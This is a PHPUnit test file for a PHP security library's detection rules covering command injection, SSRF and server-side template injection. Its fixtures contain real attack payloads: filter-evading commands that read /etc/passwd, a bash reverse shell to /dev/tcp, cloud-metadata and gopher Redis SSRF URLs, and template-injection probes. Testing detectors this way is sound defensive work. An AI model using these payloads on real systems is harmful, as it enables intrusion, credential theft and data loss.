<?php

declare(strict_types=1);

namespace voku\PhpSecurity\Tests\Unit;

use PHPUnit\Framework\TestCase;
use voku\PhpSecurity\Detection\Confidence;
use voku\PhpSecurity\Detection\Rule\CommandInjectionRule;
use voku\PhpSecurity\Detection\Rule\SsrfRule;
use voku\PhpSecurity\Detection\Rule\TemplateInjectionRule;
use voku\PhpSecurity\Detection\Severity;

final class ModernRulesTest extends TestCase
{
    public function testCommandInjectionRule(): void
    {
        $rule = new CommandInjectionRule();

        self::assertSame('CMD-001', $rule->id());
        self::assertSame(Severity::Critical, $rule->severity());
        self::assertSame(Confidence::Heuristic, $rule->confidence());

        // Malicious payloads
        self::assertTrue($rule->matches('; cat /etc/passwd'));
        self::assertTrue($rule->matches(';cat${IFS}/etc/passwd'));
        self::assertTrue($rule->matches('%3Bcat%24%7BIFS%7D%2Fetc%2Fpasswd'));
        self::assertTrue($rule->matches("127.0.0.1\ncat\${IFS}/etc/passwd"));
        self::assertTrue($rule->matches("127.0.0.1\nid\${IFS}-u"));
        self::assertTrue($rule->matches('$(cat${IFS}/etc/passwd)'));
        self::assertTrue($rule->matches('|${IFS}id${IFS}-u'));
        self::assertTrue($rule->matches('`id${IFS}-u`'));
        self::assertTrue($rule->matches('`id$IFS-u`'));
        self::assertTrue($rule->matches('&& ls -la'));
        self::assertTrue($rule->matches('| whoami'));
        self::assertTrue($rule->matches('$(id)'));
        self::assertTrue($rule->matches('`whoami`'));
        self::assertTrue($rule->matches('powershell.exe -enc aWQ='));
        self::assertTrue($rule->matches('bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'));
        self::assertTrue($rule->matches('python -c "import os; os.system(\'id\')"'));

        // Benign inputs
        self::assertFalse($rule->matches('{"id": 1, "name": "normal"}'));
        self::assertFalse($rule->matches('id desc, select 1'));
        self::assertFalse($rule->matches('hello world'));
        self::assertFalse($rule->matches('variable ${IFS} is not expanded here'));
        self::assertFalse($rule->matches('| id | ${IFS} |'));
        self::assertFalse($rule->matches('session=abc; id=${IFS}123'));
    }

    public function testSsrfRule(): void
    {
        $rule = new SsrfRule();

        self::assertSame('SSRF-001', $rule->id());
        self::assertSame(Severity::High, $rule->severity());
        self::assertSame(Confidence::Deterministic, $rule->confidence());

        // Malicious payloads
        self::assertTrue($rule->matches('http://169.254.169.254/latest/meta-data/'));
        self::assertTrue($rule->matches('http://metadata.google.internal/computeMetadata/v1/'));
        self::assertTrue($rule->matches('http://100.100.100.200/latest/meta-data/'));
        self::assertTrue($rule->matches('gopher://127.0.0.1:6379/_flushall'));
        self::assertTrue($rule->matches('dict://127.0.0.1:11211/stat'));
        self::assertTrue($rule->matches('ldap://127.0.0.1:389/'));

        // Benign inputs
        self::assertFalse($rule->matches('https://example.com/api/v1/users'));
        self::assertFalse($rule->matches('192.168.1.1'));
    }

    public function testTemplateInjectionRule(): void
    {
        $rule = new TemplateInjectionRule();

        self::assertSame('SSTI-001', $rule->id());
        self::assertSame(Severity::High, $rule->severity());
        self::assertSame(Confidence::Heuristic, $rule->confidence());

        // Malicious payloads
        self::assertTrue($rule->matches('Hello {{7*7}}'));
        self::assertTrue($rule->matches('{{_self.env}}'));
        self::assertTrue($rule->matches('{{dump(app)}}'));
        self::assertTrue($rule->matches('{php}phpinfo();{/php}'));
        self::assertTrue($rule->matches('${7*7}'));
        self::assertTrue($rule->matches('${T(java.lang.Runtime).getRuntime()}'));
        self::assertTrue($rule->matches('<%= 7*7 %>'));

        // Benign inputs
        self::assertFalse($rule->matches('Just some {normal} brackets'));
        self::assertFalse($rule->matches('function () { return 42; }'));
    }
}
